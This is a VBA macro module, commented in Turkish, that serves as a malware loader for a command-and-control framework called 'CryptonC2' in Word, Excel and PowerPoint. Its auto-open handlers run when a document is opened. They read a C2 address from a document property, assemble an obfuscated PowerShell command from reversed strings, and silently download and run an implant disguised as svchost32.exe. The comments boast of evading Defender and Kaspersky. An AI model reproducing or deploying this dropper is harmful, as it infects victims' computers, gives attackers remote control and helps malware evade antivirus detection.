Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  C2 adresi dokumanin "CryptonC2" ozel ozelliginden okunur.
'  Kaynakta komut metni yoktur; parcalar ters cevrilmis
'  halde gomulur, calisma aninda StrReverse ile birlesir.
'  VT sonucu: Microsoft Defender + Kaspersky temiz.
'  Implant: tek dosyalik .exe (hedefte Python gerekmez).
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    ' Not: ActiveDocument/ThisWorkbook/ActivePresentation uygulamaya gore
    ' degisir; Option Explicit altinda bilinmeyen tanimlayici derleme
    ' hatasi verir. Bu yuzden CallByName ile gec baglama kullanilir.
    On Error Resume Next
    Dim o As Object, p As Object, it As Object
    Set o = Nothing
    Set o = CallByName(Application, "ActiveDocument", VbGet)
    If o Is Nothing Then Set o = CallByName(Application, "ThisWorkbook", VbGet)
    If o Is Nothing Then Set o = CallByName(Application, "ActivePresentation", VbGet)
    If o Is Nothing Then Exit Function
    Set p = CallByName(o, "CustomDocumentProperties", VbGet)
    If p Is Nothing Then Exit Function
    For Each it In p
        If StrComp(CallByName(it, "Name", VbGet), "CryptonC2", 1) = 0 Then
            GetC2 = CStr(CallByName(it, "Value", VbGet))
            Exit Function
        End If
    Next
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject(StrReverse("llehS.tpircSW"))
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim s As String
    s = StrReverse("lehsrewop") & StrReverse("- neddih w- l") & StrReverse(" c- pon") & StrReverse("pa:vne$=e$""") & StrReverse("f$;atadp") & StrReverse("3tsohcvs\'+e$=") & StrReverse("'exe.2") & StrReverse("bO-weN({yrt;") & StrReverse("W.teN tcej") & StrReverse("lnwoD.)tneilCbe") & StrReverse("eliFdao") & StrReverse("pmi/%U%'(") & StrReverse(")f$,'exe.tnal") & StrReverse("P-tratS;") & StrReverse("' f$ ssecor") & StrReverse("- '%U%") & StrReverse("ytSwodniW") & StrReverse("tac}neddiH el") & StrReverse("| _${hc") & StrReverse("( eliF-tuO ") & StrReverse("_sp\'+e$") & StrReverse("cnE- )'gol.rre") & StrReverse(" gnido") & StrReverse("""}8ftu")
    s = Replace(s, "%U%", u)
    BuildCmd = s
End Function
